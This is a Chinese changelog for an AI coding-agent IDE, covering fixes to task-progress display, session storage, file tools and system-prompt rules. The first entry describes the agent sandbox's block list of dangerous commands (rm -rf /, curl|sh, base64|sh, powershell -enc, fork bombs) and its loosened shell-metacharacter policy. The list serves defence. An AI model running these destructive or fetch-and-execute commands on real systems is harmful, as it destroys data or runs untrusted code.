  - **沙箱层（permission.rs）**：移除对 shell 元字符的 blanket 禁止。`run_command` 本身通过 shell 执行（Windows `cmd /C`、类 Unix `sh -c`），`&&`/`;`/`|`/`>` 是 shell 核心能力，全部禁止会让 shell 失去意义。真正的危险模式（`rm -rf /`、`curl|sh`、`eval`、`base64|sh`、`powershell -enc`、fork 炸弹等）仍由 `DANGEROUS_PATTERNS` 与执行层 `is_dangerous_command` 精确拦截，后者无论审批结果如何都会执行，因此移除 blanket 禁止不降低安全性
  - **执行层（executor.rs）**：`is_dangerous_command` 继续精确拦截高危模式（管道到 shell、eval/exec/source、`$()`/反引号命令替换、`$IFS`、`curl|wget|sh`、`powershell -enc`/`iex`、重定向到系统关键文件、fork 炸弹、`rm -rf` 系统目录等），合法 shell 用法（`ls | grep`、`cmd1 && cmd2`、`cat > out.txt`）正常放行
  - **系统提示词（context.rs）**：明确 `run_command` 天然支持常规 shell 组合（`&&`/`;`/`|`/`>`/`<`/`$VAR`），仅禁止高危模式；需要批量、循环或复杂组合操作时**优先写脚本文件再执行**——Windows 生成 `.ps1` 用 `pwsh -File` 执行、类 Unix 生成 `.sh` 用 `bash script.sh` 执行，比单行串联更高效、更易调试，短脚本（<10 行）也可用 `run_python`/`run_javascript`
  - **命令白名单（config.rs）**：加入 `pwsh`/`powershell`/`bash`/`sh` 脚本解释器（与 `python`/`node` 同理，用于执行 Agent 自己生成的脚本文件），危险模式仍由两层检测精确拦截

### 测试
- 新增 `test_check_command_allows_legitimate_shell_usage`（合法 shell 串联/管道/重定向放行）、`test_check_command_still_blocks_dangerous_patterns`（危险模式仍拦截）2 个沙箱回归测试；cncoder-core 1808 个、cncoder-tools 756 个、cncoder-sandbox 80 个、前端 187 个测试全部通过

## [1.0.107] - 2026-08-20

### 修复
- **任务中断后缺少任务总结**：用户中断任务（点击停止）后，此前对话直接戛然而止，没有结构化收尾总结。本次在 `stop_inference` 中基于已收集的事件（任务步骤、工具调用次数）自动生成「任务完成（已中断）」结构化总结：列出各步骤完成/未完成状态、中断原因与工具调用次数，推送 `inference_complete` 事件并持久化到会话，前端在停止时先冲刷残留流式缓冲再渲染总结，确保中断后也能看到规范 Markdown 收尾
- **切换对话后任务进度条消失**：此前仅从历史加载的会话能恢复任务进度，运行中会话的实时事件未缓存，切换标签后 `clearEvents` 清空任务步骤导致进度条消失。本次在事件消费处将实时事件同步缓存到 `sessionEventsRef`，切换标签/回放时从缓存恢复最后一个 `task_steps` 事件，进度条跨会话切换不丢失
- **模型反复用 shell 元字符命令试错（系统提示词强化）**：模型在 Windows 下反复尝试 `&&`/`;`/管道串联命令被沙箱拒绝后才回头换方案，浪费迭代。本次系统提示词明确：① `run_command` 执行前必须确认操作系统并使用平台原生兼容命令；② **禁止使用任何 shell 元字符**（`&&`、`||`、`|`、`;`、`>`、`<`、反引号、`$()` 等），一次只执行一条命令，需要批量/循环/管道时改用 `run_python`/`run_javascript`；③ **使用 `docker_run` 前必须先确认 Docker 可用**（先 `run_command` 执行 `docker version` 检查），不可用立即改用本地命令，不要反复尝试
- **shell 元字符拒绝提示不明确**：沙箱拒绝命令时仅提示"包含 shell 元字符"，未说明被禁字符与替代方案。本次拒绝提示明确列出被禁字符、解释原因（防止命令注入），并给出替代指引（逐条执行或改用脚本工具），避免模型反复用元字符命令试错

### 测试
- 新增 3 个前端测试：中断时 `inference_complete` 总结渲染、正常流式不重复渲染、残留流式缓冲存在时总结不重复；cncoder-core 1807 个、cncoder-tools 756 个、前端 187 个测试全部通过

## [1.0.106] - 2026-08-20

### 修复
- **任务进度条不及时更新（根因修复）**：此前任务进度条仅依赖模型输出 `[task-step]`/`[task-current N]` 标记更新，模型调用 `todo_write` 工具后不再输出标记时进度条会停滞不更新（任务全部完成仍显示 0 完成）。本次在 `todo_write` 工具执行成功后自动解析 todos 列表：提取任务描述作为步骤、统计 `completed` 状态作为完成数，实时发射 `TaskSteps` 事件驱动进度条更新；支持 `merge=true` 部分更新（按描述匹配更新状态、新任务追加到末尾），并新增 `task_step_statuses` 状态字段持久化合并进度。同时修复 `execute_todo_write` 只读取 `content` 字段、模型输出 `description` 字段时全部显示"未命名任务"的问题（现兼容两种字段名）
- **任务总结编号列表被拆行**：模型把有序列表编号与正文分行输出（如 `1` 独占一行、正文在下一行）时，CommonMark 无法识别为列表项导致逐行断裂。`preprocessMarkdown` 新增规则：行首孤立编号（`1` 或 `1.` 独占一行）与下一行正文合并为有序列表项（`1. 正文`），且编号后跟空行时不合并避免误伤

### 测试
- 新增 `test_todo_write_full_list_syncs_task_steps`、`test_todo_write_content_field_syncs_task_steps`、`test_todo_write_merge_partial_update`、`test_todo_write_empty_no_event` 4 个后端回归测试；新增「孤立编号与正文合并」3 个前端测试；cncoder-core 1808 个、cncoder-tools 756 个、前端 184 个测试全部通过

## [1.0.105] - 2026-08-19

### 新增
- **标签页右键菜单**：在文件编辑区标签栏的任意标签上右键弹出菜单，包含 14 项操作：
  - 保存 / 保存关闭 / 关闭（单个标签）
  - 全部保存 / 全部保存关闭 / 全部关闭（批量操作，保留固定标签）
  - 关闭其它 / 关闭右侧选项卡 / 关闭左侧选项卡（按显示顺序，保留固定标签）
  - 关闭已经保存（关闭无未保存修改的标签，保留固定标签）
  - 固定 / 取消固定（互斥，固定标签显示锁图标并排在标签栏左侧，不参与任何批量关闭）
  - 复制路径 / 在资源管理器中显示
- **批量关闭确认**：批量关闭涉及未保存修改时，确认对话框会列出所有受影响文件名（如 `"a.rs、b.rs" 等 2 个文件有未保存的修改`）
- **其它细节**：标签悬停显示完整文件路径；右键菜单靠近屏幕边缘时自动钳制位置避免溢出

### 测试
- 新增 `sortTabsForDisplay` 单元测试 4 个（固定标签排序、相对顺序保持、全固定、空数组）；前端测试 167 个全部通过

## [1.0.104] - 2026-08-19

### 修复
- **ask_user 调用后会话直接停止（根因修复）**：模型调用 `ask_user` 工具时，Agent 此前直接执行工具并继续，导致会话在"询问用户"后立即结束，用户根本没有机会回答。本次新增 ask_user 暂停-恢复机制：后端在 `step_execute` 检测到 `ask_user` 调用时发送工具调用开始事件并暂停在 `WaitingApproval` 状态，通过新增的 `user_input` 通道等待用户回答；前端新增 `AskUserCard` 交互卡片渲染问题与选项按钮，用户选择后调用新增的 `submit_user_input` Tauri 命令提交回答，Agent 收到后作为 user 消息注入并继续执行
- **任务清单 Markdown 渲染修复**：① 编号列表项被上一行吞并（如 `...转换功能5. 测试验证` 挤在同一行）时，`preprocessMarkdown` 现在会在中文后紧跟编号项处补换行，使 `5. 测试验证` 独立成行；② 无序列表项被吞并（如 `迁移- PSR-4`）同样补换行；③ 标题 `###xxx` 无空格时补空格（CommonMark 要求 `#` 后必须有空格才识别为标题），修复"方案对比前出现三个 # 号"的渲染问题；④ 任务进度条步骤标签新增轻量级行内 Markdown 渲染（`**加粗**`/`*斜体*`/`` `代码` ``），不再显示原始标记
- **盲目规划不探索项目（系统提示词强化）**：新增核心原则「规划/分析前必须先探索」——任何涉及规划/方案/分析/迁移/重构/评估/对比的任务必须先 `list_directory` 并阅读关键文件，禁止在未读取任何项目文件的情况下输出方案对比、推荐技术栈或迁移步骤；即使认为"全新规划不需要查看原项目"也要先确认目录内容。同时强化输出格式规则：禁止把下一项编号直接接在上一项文字末尾

### 测试
- 新增 `test_run_ask_user_pause_and_resume`（ask_user 暂停-恢复全流程）、`test_run_ask_user_headless_no_pause`（Headless 模式回退普通执行）、`test_system_prompt_requires_exploration_before_planning`、`test_system_prompt_requires_list_newline` 4 个回归测试；cncoder-core 1804 个、cncoder-tools 756 个、前端 163 个测试全部通过

## [1.0.103] - 2026-08-19

### 修复
- **探索新项目时默认按 Rust 项目处理（根因修复）**：首轮注入的 few-shot 工具调用示例全部硬编码 Rust 场景（编辑 `src/main.rs`、搜索 `*.rs` 文件、运行 `cargo test`），导致模型对任何新项目（如 ASP/PHP/HTML 项目）都产生"默认 Rust"的强烈倾向。本次将 few-shot 示例全部语言中立化：编辑 `docs/guide.md` 纯文本、搜索通用 `config` 文件与 `TODO` 标记、`git status` 验证修改；并在系统提示词中明确"不要预设项目语言，先 `list_directory` 根据实际扩展名/配置文件判断技术栈"
- **新增回归测试**：`test_few_shot_messages_are_language_neutral` 断言 few-shot 示例中不含 `main.rs`/`cargo`/`println`/`*.rs`/`parse_config`/`tokio` 等 Rust 特定内容，防止未来回退；context 模块 78 个、cncoder-core 完整 1800 个测试全部通过

## [1.0.102] - 2026-08-19

### 修复
- **任务进度条在 GUI 会话中完全不显示（根因修复）**：`sync_task_steps` 此前仅在 `run_single`（Headless/子代理路径）中被调用，而 GUI 聊天窗口实际走的是 `run` 方法，其推理路径 `step_infer` / `step_infer_with_provider` 中未调用该函数，导致即使模型按系统提示词输出了 `[task-step]` 标记，也不会发送 `TaskSteps` 事件，顶部「任务进度」折叠条永远不会出现。本次在两处推理完成点补上 `sync_task_steps` 调用，模型输出后立即解析并发送任务步骤事件
- **新增回归测试**：`test_run_emits_task_steps_event` 验证 `run` 全流程模型输出 `[task-step]` 标记时会发送 `TaskSteps` 事件（此前该测试因主路径未接线而失败），连同 `sync_task_steps` 相关 5 个测试全部通过；agent 模块 185 个、cncoder-core 完整 1799 个测试全部通过

## [1.0.101] - 2026-08-19

### 调整
- **AI 面板宽度优化**：最小拖动宽度由 500px 调整为 400px（拖动分隔条可收得更窄），启动后 AI 面板初始宽度由 360px 调整为 450px（默认更宽，提升阅读体验）

## [1.0.100] - 2026-08-19

### 新增（内置 MCP filesystem 工具全面提升，借鉴 jcode read/ls/find）
- **read_file**：自动检测二进制文件（前 8KB 含 null 字节即拒绝并提示）；多编码解码（UTF-8/GBK/Shift_JIS/Big5）；默认带行号输出；超长行（>2000 字符）截断；文件不存在时扫描同目录给出相似文件建议；支持 `start_line`/`end_line`（1-based）与 `offset`/`limit`（0-based）两种行范围风格（互斥校验）；支持 `max_bytes` 预算截断并提示续读
- **list_directory**：支持 `recursive` 递归模式（自动跳过 node_modules/target/.git 等大型目录）；`include_hidden` 隐藏文件开关；`limit` 数量上限（默认 500）；每个条目返回大小（含人类可读格式）、修改时间、类型；输出文件/目录计数与截断标记
- **search_files**：自动跳过 node_modules/target/.git 等被忽略目录（避免结果污染）；`limit` 上限（默认 200）；结果含大小、修改时间；输出 `skipped_ignored` 统计
- **get_file_info**：新增文件类型分类（源码/文本/图片/可执行/压缩/文档/其他）、二进制提示、创建/修改/访问时间戳、扩展名、人类可读大小
- **read_file_lines**：参数校验（start/end ≥ 1、end ≥ start、起始行不超总行数）；二进制文件检测；带行号输出；超长行截断

### 安全加固
- **路径解析统一复用 `resolve_path`**：内置 filesystem 工具原使用简单的 `resolve_safe_path`（仅拼接路径，无安全防护），现统一复用 executor 的 `resolve_path`（NUL 字节过滤、路径遍历防护、工作目录限制、受保护文件检查），彻底封堵路径穿越与敏感文件读取漏洞

### 测试
- `cncoder-tools` 新增 13 个单元测试（二进制检测、大小格式化、忽略目录、相似文件建议、行范围、递归列表、glob 搜索、文件信息、参数校验、路径穿越拦截），全部通过；`cncoder-tools` 共 809 个测试通过

## [1.0.99] - 2026-08-18

### 新增
- **聊天窗口最小宽度 500px**：拖动聊天面板分隔条调节宽度时，最小宽度从统一的 200px 提升为 500px，避免误拖导致聊天区过窄无法阅读

### 修复
- **任务进度条未出现（LLM 输出「📌 实施计划」表格时）**：此前任务进度仅识别 `[task-step]` 标记，LLM 用编号表格/列表展示步骤（如「📌 实施计划（8 步）」+ `1\t内容\t说明` 表格行）时无法解析，顶部任务进度条不显示。本次：
  - **后端回退解析**：`sync_task_steps` 在标记解析为空且尚无计划时，回退解析「计划/步骤」段落中的编号列表（`1. xxx`/`1、xxx`）与表格行（`1\t内容\t说明`/`| 1 | 内容 |`），并增强计划标题识别（支持「Task Plan」等英文标题、过滤「这不是计划」等否定语境与普通编号列表）
  - **系统提示词强化**：明确要求所有非平凡任务必须输出 `[task-step]` 标记，即使正文用表格展示步骤也必须同时输出标记，保证进度条稳定显示
  - **新增 8 个单元测试**：覆盖标记解析、表格回退解析（用户实测 8 步场景）、编号列表、否定语境过滤、多分隔符步骤行等
- **任务完成总结末尾残留 `<summary-end>`**：`stripSummaryMarkers` 原正则仅匹配 `</summary-end>`（带斜杠），部分模型输出 `<summary-end>`（无斜杠）导致标签残留。现兼容两种写法，且无论标签出现在内容何处都剥离
- **任务完成统计行缺失**：`appendEvents` 的 `done` 分支原假设「最后一个 assistant 就是 items 最后一项」，但 `session_stats` 事件已在 items 末尾插入「📊 本轮对话」统计行，导致总结 `<summary-start>` 注入失败、统计行也不显示。现改为跨批次判断「最后一个 user 消息之后是否执行过工具调用」，并定位最后一个 assistant 消息注入标志；新增 4 个前端单测覆盖真实流式分批场景
- **前端构建类型错误**：`chatTransformers.ts` 中 assistant 类型收窄缺失导致 `tsc` 报错，补显式类型判断

### 改进（借鉴 jcode 提升基本工具功能与调用成功率）
- **read_file**：文件不存在时扫描同目录给出相似文件建议（帮助模型从路径拼写错误恢复）；超长行（>2000 字符）截断显示避免撑爆上下文；支持 `start_line`/`end_line`（1-based）与 `offset`/`limit`（0-based）两种行范围风格（互斥校验）；截断后给出精确续读 `offset` 提示
- **edit_file**：`old_str` 与 `new_str` 相同时拒绝无意义编辑；支持 `replace_all` 全部替换；支持 `start_line` 缩小多匹配搜索范围；编辑后输出带行号的紧凑 diff 与「编辑后上下文」回显（帮助模型确认修改结果并连续编辑）
- **grep_search**：支持参数别名（`query`→`pattern`、`include`/`glob`→`file_pattern`），提高模型调用成功率
- **ask_user**：支持 `options` 选项列表，编号输出方便用户直接选择
- **run_command**：超时提示明确 `timeout_ms` 单位为毫秒（如 1000=1 秒），避免模型误当秒传参

### 测试
- `cncoder-tools` 743 个单测、`cncoder-core` 1793 个单测、`boundary_resource_fault` 10 个集成测试全部通过；前端 `chatTransformers` 38 个单测通过；`tsc && vite build` 生产构建通过

## [1.0.98] - 2026-08-18

### 修复
- **根治「窗口卡死 + 停止按钮无效 + 一直思考中」**：模型 API 连接挂起时，Agent 推理卡在连接阶段（`step_infer` 的 router 分支直接 `await try_route_stream_inference`，其连接阶段不感知取消信号），前端收不到任何事件，表现为一直思考中、输出也没有、停止按钮无效，最终由 1800s 外层超时兜底。本次修复：
  - **后端：router 分支加取消 + 超时包装**：`step_infer` 的 router 分支改为 `tokio::select! { biased; 取消优先; timeout(inference_timeout_secs=120s, try_route_stream_inference) }`。取消信号到达时立即返回（drop 底层 future 会中断连接中的请求）；流式推理超时后回退到路由非流式推理，不再无限挂起
  - **后端：子代理流消费支持取消**：`infer_stream`（run_single/子代理路径）的流消费循环由 `while let Some(chunk) = stream.next().await` 改为 `tokio::select!` 监听取消信号，子代理/批量任务挂起时也能立即响应停止按钮
  - **后端：路由非流式回退同样加取消 + 超时保护**：流式超时回退的 `try_route_non_stream_inference`（`router.route_and_chat`）此前无保护，若非流式调用在连接阶段挂起仍会卡到外层 1800s；现同样用 `tokio::select!` 包装，取消立即返回、超时（120s）直接终止本次推理并报错，杜绝任何路径的无限挂起
  - **前端：停止按钮乐观重置**：`stopInference` 点击后立即重置 `isRunning` 并清空 spinner，再异步调用后端 `stop_inference`。即使后端命令因 tokio worker 被阻塞或 IPC 异常而挂起，UI 也能立即退出「思考中」，保证停止按钮始终可用
  - **前端：修复 ReactMarkdown key 反模式**：`<ReactMarkdown key={processed}>` 将 key 绑定到完整 markdown 字符串，内容变化时整树卸载重挂载 + Prism 全量高亮，长会话/大代码块时阻塞主线程导致窗口假死。改为稳定 key，React 复用 DOM 树，仅更新变化部分

### 测试
- `cncoder-core` 编译通过；前端 `tsc --noEmit` 通过；`chatTransformers` 等 152 个前端单测通过（2 个既有失败 `formatCost`/`StatusBar` 与本次改动无关）

## [1.0.97] - 2026-08-18

### 修复
- **重新平衡「启动假死」修复，恢复会话内容可读性**：v1.0.96 为根治启动卡顿，对 `get_session` 的事件回放设置了 4000 条上限——超限后前端回退用紧凑的 `messages` 重建对话，虽然加载变快，但丢失了工具调用卡片、思考过程、任务总结分隔线等结构化信息，长会话变成无法阅读的纯文本堆叠。本次改为「从源头控制文件体积，而非事后截断」：
  - **统一事件持久化过滤**：在 core 新增 `AgentStreamEvent::should_persist()`，持久化时剔除仅用于流式/账本的 5 类高频事件（`StateChanged` 状态变更、`Token` 流式增量、`CommandOutput` 命令输出、`RuleTriggered` 规则日志、`StreamKeepalive` 心跳），其余结构化事件（用户消息、`InferenceComplete` 完整正文、`Thinking` 推理、工具调用、任务总结、计划/审查/简化、会话统计、任务步骤等）原样保留。`Token` 的最终文本已由对应的 `InferenceComplete.content` 完整承载，剔除 Token 对正文无损
  - **移除 `get_session` 4000 条上限**：由于落盘前已剔除了海量账本事件，会话文件体积始终受控，`get_session` 现在始终回放全量（精简后的）事件，前端据此重建出结构完整、可读的对话（推理块、工具调用卡片、任务总结分隔线俱全）
  - **存量超大文件按同规则压缩**：`SessionStore::compact_oversized` 从「仅剔 StateChanged」升级为按 `should_persist()` 剔除全部 5 类账本事件，把历史遗留、仅剔过 StateChanged 仍残留海量 Token/CommandOutput 的文件也压缩回合理体积
  - **前端按 `InferenceComplete` 重建助手正文**：`rebuildDisplayItemsFromEvents` 新增 `inference_complete` 分支，当段落无 Token 事件时用其 `content` 补全助手正文、保留已有思考（reasoning）；若旧文件仍有 Token（未压缩），仍以 Token 为准、不重复拼接

### 测试
- `cncoder-core`、`cncoder-gui` 编译通过；`chatTransformers` 33 个单测全部通过；前端 `tsc --noEmit` 通过

## [1.0.96] - 2026-08-18

### 修复
- **根治启动假死（加载对话需 1 分钟、关闭/拖动窗口卡死）**：根因是历史版本将海量 `StateChanged` 状态变更事件无上限持久化，导致单个会话 JSON 膨胀到数百 MB（实测一个会话达 246MB、数百万条事件）。即使可见聊天内容很少，`get_session` 内部也会 `load()` 整份文件并把海量事件跨 IPC 返回给前端，`JSON.parse` 直接阻塞 JS 主线程。本次：
  - **持久化剔除 `StateChanged`**：`persist_session_snapshot` 落盘前统一过滤掉无展示价值的 `StateChanged` 事件，从源头杜绝会话文件再次膨胀
  - **`get_session` 事件回放截断**：事件数超过 4000 条时不再回放明细事件，前端回退用紧凑的 `messages` 重建对话（对话显示仍完整）
  - **后台压缩超大历史会话**：启动 1.5 秒后在 tokio 线程后台遍历会话目录，对超过 5MB 的存量文件剔除 `StateChanged` 后重写（不阻塞 UI），把历史超大文件压缩回合理体积（实测 246MB → 0.66MB）
- **乱码修复**：`read_file`/`format_file`/多行替换/全文搜索等读取用户文件内容的场景，统一改为 `decode_file_content` 多编码解码——优先 UTF-8，其次按 GBK → Shift_JIS → Big5 兜底，并处理 UTF-8/UTF-16 的 BOM。中文以 GBK 编码保存的代码文件不再显示为乱码（应用自身的 UTF-8 JSON 配置读取保持不变）

### 新增
- **输入/输出 Tokens 千分位显示**：仪表盘 Token 用量按从右向左每三位加逗号显示（如 12,345,678）

### 改进
- **文件变动统计只显示非零项**：原「共 1 个文件（修改 1 · 新增 0 · 删除 0）」改为仅展示非零分类，如「共 1 个文件（修改 1）」
- **中断提示持久化**：用户中断任务后显示的深黄提示（如「⚠ 用户手工中断」）现会持久化到会话文件；关闭并重新打开应用后仍能恢复显示，不再丢失

### 测试
- `cncoder-core` 新增 `SessionStore::compact_oversized` 单元逻辑并实测压缩 246MB 会话文件成功；`cargo check -p cncoder-gui` 与前端 `tsc --noEmit` 通过

## [1.0.95] - 2026-08-18

### 新增
- **勾选式「任务进度」步骤清单**：聊天窗口顶部的任务进度条不再堆叠显示「执行 edit_file…」等工具调用流水，改为按步骤展示。系统提示词要求 LLM 把复杂任务拆分为若干步骤，并用 `[task-step]步骤描述[/task-step]`（声明步骤表）与 `[task-current N]`（声明已完成的步数）标记驱动进度。任务进度条仅显示「任务进度 + N/M 步已完成」，点击展开为一份每行一个步骤的清单：已完成步骤前打勾、文字灰显带删除线；未完成步骤文字为高亮色（深色主题白、浅色主题黑）。迭代轮次（Iter:17/150）仍保留在窗口最底部行。

### 实现
- **后端全链路打通**：`agent.rs` 新增 `AgentStreamEvent::TaskSteps` 事件与 `sync_task_steps` 解析逻辑；`lib.rs` 补齐 TaskSteps 事件的实时推送序列化与会话历史持久化序列化两个 match arm；8 处 `AgentLoopState` 初始化补上 `task_steps`/`task_current` 字段；任务结束时自动把当前步数推进到步骤总数（全部勾选）
- **前端状态消费**：`types/index.ts` 的 `AgentStreamEvent` 增加 `steps` 字段，`useAgent` 监听 `task_steps` 事件更新 `taskSteps` 状态；`ChatPanel` 重写 `TaskProgressBar` 为勾选式清单，并新增 `stripTaskStepMarkers` 把 `[task-step]`/`[task-current]` 标记从正文剥离，不干扰对话显示；会话重载忽略 `task_steps` 事件不产生显示项

### 测试
- `cncoder-core` 与 `cncoder-gui` 编译通过；`chatTransformers` 33 个单测全部通过；前端 `tsc --noEmit` 通过

## [1.0.94] - 2026-08-18

### 修复
- **总结流式阶段不再裸露原始 Markdown**：`<summary-start>` 标志只在 run 结束时注入，导致总结流式输出期间判断不出是总结、直接把原始 Markdown 逐字展示。现为流式助手消息增加 `likelySummary` 判定——只要正文出现在工具调用之后，流式期间即显示「正在生成任务完成总结…」旋转动画，完成后仍一次性渲染「分隔线 + 结构化 Markdown」，全程不再出现未格式化的原始文本
- **会话重载路径也按标志识别历史总结**：此前标志注入只发生在实时流式的 `appendEvents`，重载历史会话时无法识别总结。现 `rebuildDisplayItemsFromEvents` 同样为「工具调用之后流出」的最后助手消息补上 `<summary-start>`，历史总结也能正确显示分隔线；并修正「工具调用前的中间陈述被误判为总结」的边界问题
- **列表粘连 bug**：总结中编号/项目列表末尾的结束语（如「这是一个功能非常全面的 Web 图片处理工具了！」）被 LLM 直接粘在最后一个列表项之后，导致被误当成新增列表项（如把 18 个功能误数成 19 个）。系统提示词已强制要求「列表与结束语之间必须用空行隔开、独立成段」（覆盖 context.rs 与 agent.rs 各注入收尾提示）

### 测试
- `chatTransformers` 单测新增 5 项：流式阶段 `likelySummary` 判定、纯问答不误判、rebuild 路径注入标志、纯问答 rebuild 不注入；连同既有共 33 个全部通过。前端 `tsc --noEmit` 通过

## [1.0.93] - 2026-08-18

### 修复
- **<summary-start> 总结标志功能真正完善**：此前 v1.0.92 依赖模型主动输出 `<summary-start>` 标志并保留 `## 任务完成` 标题兜底；但若总结以「Bug已修复！」「功能添加完成！」等任意文案开头，标题兜底依然无法识别。现彻底废弃标题开头兜底识别，改为由前端在 run 结束时，若本轮执行过工具调用，则为最后一个助手消息内容补上 `<summary-start>` 开头标志——无论总结以何种文案开头，都能仅凭该标志被可靠识别为总结，并正确渲染「分隔线 + 结构化 Markdown」；纯问答（无工具调用）不会误标。

### 测试
- 新增「工具调用式任务完成后注入 `<summary-start>` 标志」「纯问答不注入标志」两个单测；修正两处因 `task_summary` 卡片导致的过时断言。`chatTransformers` 单测共 29 个全部通过。

## [1.0.92] - 2026-08-18

### 新增
- **任务中断提醒**：当任务被「用户手工中断」（停止按钮）、运行超时自动重置、长时间无响应等中断时，在输出停止后的内容之后另起一行，用深黄字显示相应提示（如「⚠ 用户手工中断」）

### 修复
- **任务完成总结识别回归（v1.0.91）**：v1.0.91 仅按 `<summary-start>` 标志识别总结，但模型实际输出的是 `## 任务完成` 标题，导致总结既无法触发「正在生成任务完成总结…」效果、也不显示分隔线、且流式时直接裸露原始 Markdown。已恢复对 `## 任务完成` / `## 任务总结` 标题开头的兜底识别，同时保留 `<summary-start>` 新标志支持（可兼容任意总结开头文案）；总结分隔线与生成动画恢复正常

### 优化
- **思考过程折叠预览字数**：由 25 字提升至 60 字，折叠前可看到更多思考内容

## [1.0.91] - 2026-08-18

### 新增
- **总结确定性输出标志**：系统提示词要求 LLM 用 `<summary-start>` / `</summary-end>` 包裹任务完成总结，前端据此判定总结内容，不再依赖「`## 任务完成` / `## 任务总结`」等开头文本，总结无论以「Bug已修复！」「功能添加完成！」等何种开头都能被准确识别
- **总结分隔线美化**：总结内容与前面的任务过程间新增一条自然的分隔线——左侧为 16x16 的 Logo 装饰图，右侧为从左到右渐隐的细线，美观且不刻意

### 优化
- **完成信号增强**：自主模式的任务完成检测（Goal Gate）新增 `<summary-start>` 强完成信号，模型输出总结标志即视为本轮任务完成
- **收尾提示一致性**：最大迭代次数收尾提示、续写提示等同步要求模型输出 `<summary-start>`/`</summary-end>` 包裹的总结

## [1.0.90] - 2026-08-18

### 修复
- **HTML 预览空白/被阻止**：Tauri CSP 新增 `frame-src` 显式放行本地回环（127.0.0.1 / localhost）及 data/blob，解决 iframe 加载本地预览服务器页面被 CSP 拦截的问题；iframe sandbox 补 `allow-same-origin`，使相对路径 fetch / localStorage 等 API 可正常工作
- **文件变动确认按钮不联动**：新增后端 `session-changes-updated` 事件广播（`accept_all` / `revert_all` / `revert_file` / 新增 `accept_session_file`），聊天卡片与编辑器 diff 模式同时监听该事件，任意一处点击接受/拒绝，另一侧按钮同步消失，状态完全一致

### 优化
- **思考过程折叠**：预览长度从 15 字增至 25 字；整轮流式输出期间所有思考段落全展开（不折叠），本轮完成后超长段才自动折叠，避免流式中频繁折叠造成阅读断层
- **任务完成总结**：总结内容不再折叠，全部完整显示；启用 GFM 表格插件（`remark-gfm`），Markdown 表格正确渲染并带交替行色美化；总结流式期间显示「正在生成任务完成总结…」+ 加载动画，完成后一次性渲染完整 Markdown，避免流式中显示未格式化的原始文本
- **AI 面板优先保留**：ChatPanel 改为始终挂载（非 chat 面板时用 CSS 隐藏而非卸载），Git / 会话历史 / 插件管理器 / 记忆 / 任务树 / 子智能体 等面板改为覆盖层显示，关闭任意面板后自动回退到 AI 面板，对话状态与流式进度不再因切面板而丢失

## [1.0.89] - 2026-08-18

### 新增
- **任务完成总结规范 Markdown 化**：系统提示词要求 LLM 用 `## 任务完成` 标题 + 列表/加粗分区的规范 Markdown 输出总结，CnCoder 直接渲染，格式化更清晰
- **任务进度折叠条**：聊天窗口顶部吸附一行「任务进度（当前/总数）」及「完成步数」，点击展开执行步骤列表、再点或点击外部折叠，展开区最大高度 450px 带滚动条
- **HTML 文件预览增强**：资源管理器打开 HTML 预览时启用临时本地 HTTP 服务器（axum + ServeDir）提供文件服务，相对路径 JS/CSS 可正常加载；关闭预览或切换标签时自动停止服务器

### 优化
- **思考过程折叠**：完成态仅保留前 15 字预览，其余自动折叠，点击可展开；流式输出时保持全量展示

## [1.0.88] - 2026-08-17

### 修复
- **基本命令执行全部超时（根因修复）**：Windows 下 `run_command` / `run_python` / `run_javascript` 等工具运行 `cmd /C` 时常挂起不退出（0 CPU、无子进程、永不结束），导致工具超时失败。定位到进程创建标志 `CREATE_NO_WINDOW | DETACHED_PROCESS`（`0x08000000 | 0x00000004`）中，`DETACHED_PROCESS` 与管道重定向 stdio 组合会令 `cmd` 挂起。已将所有 `NO_CONSOLE_FLAGS` 改为仅 `CREATE_NO_WINDOW`（覆盖 executor / process_tree / sandbox / GUI git 子进程四处），命令正常秒级退出
- **新增回归测试**：`test_run_command_cmd_join_nowindow_no_hang` 在 Windows 上验证 `cmd /C echo` 配合管道 stdio 能快速退出，防止该问题再次引入
- **工具健壮性延续**：`analyze_project_structure` 补齐实现、路径大小写不敏感校验（`path_lexically_within`）、`run_command` 无效 cwd 回退、`list_directory` 跳过不可读条目等

## [1.0.87] - 2026-08-17

### 修复
- **窗口左上角 Logo 图标**：将内置 SVG 图标替换为 `public/logo.png` 图片，Logo 显示正确
- **窗口控制按钮点击区域**：将 `.window-control-btn` 的 `height: 100%` 改为固定 `36px`，使最小化/最大化/关闭按钮可点击区域占满标题栏整行高度

## [1.0.86] - 2026-08-16

### 新增
- **标题栏重设计**：左上角新增 Logo + CnCoder + 版本号，50px 间隔后保留工具栏按钮
- **编辑/帮助菜单**：标题栏右侧新增"编辑"菜单（撤销/重做/复制/剪切/粘贴 + 快捷键）和"帮助"菜单（显示更新日志/检查更新/帮助文档/关于）
- **文件树路径显示**：项目根目录路径移至资源管理器文件列表第一行

### 修复
- **窗口拖拽失效**：改用 `onMouseDown` + `startDragging()` 替代 `data-tauri-drag-region` 属性，修复窗口无法拖拽的问题

## [1.0.85] - 2026-08-16

### 修复
- **关闭确认文案冗余**：移除"未保存的对话进度可能会丢失"文案，已有自动保存机制
- **新会话恢复丢失**：`new_session` 新增 `save_last_session_id` 调用；`OPEN_SESSIONS_KEY` 持久化不再排除空会话，确保新创建的会话重启后也能恢复
- **文件变动卡片位置错误**：`appendEvents` 和 `rebuildDisplayItemsFromEvents` 新增 `task_summary` 末尾固定逻辑，确保文件变动卡片始终显示在对话最底部
- **总结输出乱码**：修复 `guard_context_overflow` 中 `max_chars` 字符数被误当字节数传入 `truncate_str_boundary`，改用 `chars().take()` 实现字符级安全截断，避免 CJK 多字节字符被截断丢失

## [1.0.84] - 2026-08-16

### 修复
- **AI 引用不存在的文件**：系统提示词新增"只引用已确认存在的文件"规则，禁止 AI 凭空编造文件名
- **Git 面板无仓库初始化功能**：新增 `git_init`/`git_is_repo` Tauri 命令；GitPanel 打开时先检查是否为 Git 仓库，若不是则显示"初始化 Git 仓库"引导界面，点击即可初始化
- **Git 面板错误提示优化**：移除"打开设置"的 toast 错误提示，改为内联引导 UI，提升用户体验

## [1.0.83] - 2026-08-16

### 修复
- **search_files 不搜索 html 文件**：系统提示词新增"了解项目结构时先 `list_directory` 查看目录内容，禁止凭猜测扩展名搜索"规则；`SOURCE_EXTENSIONS` 新增 `.html`/`.css`/`.vue`/`.sql`/`.sh` 等扩展名；`repo_map.detect_language` 新增 Html/Css/Vue 语言支持
- **提问格式改为选择题**：`ask_user` 工具描述改为"必须提供选项，最后一项为'其它'"；系统提示词新增"提问必须给选项，禁止开放式问题"规则
- **用户提问交互**：`ask_user` 工具的 `options` 参数改为必填（`minItems: 2`），引导 AI 设计选择题

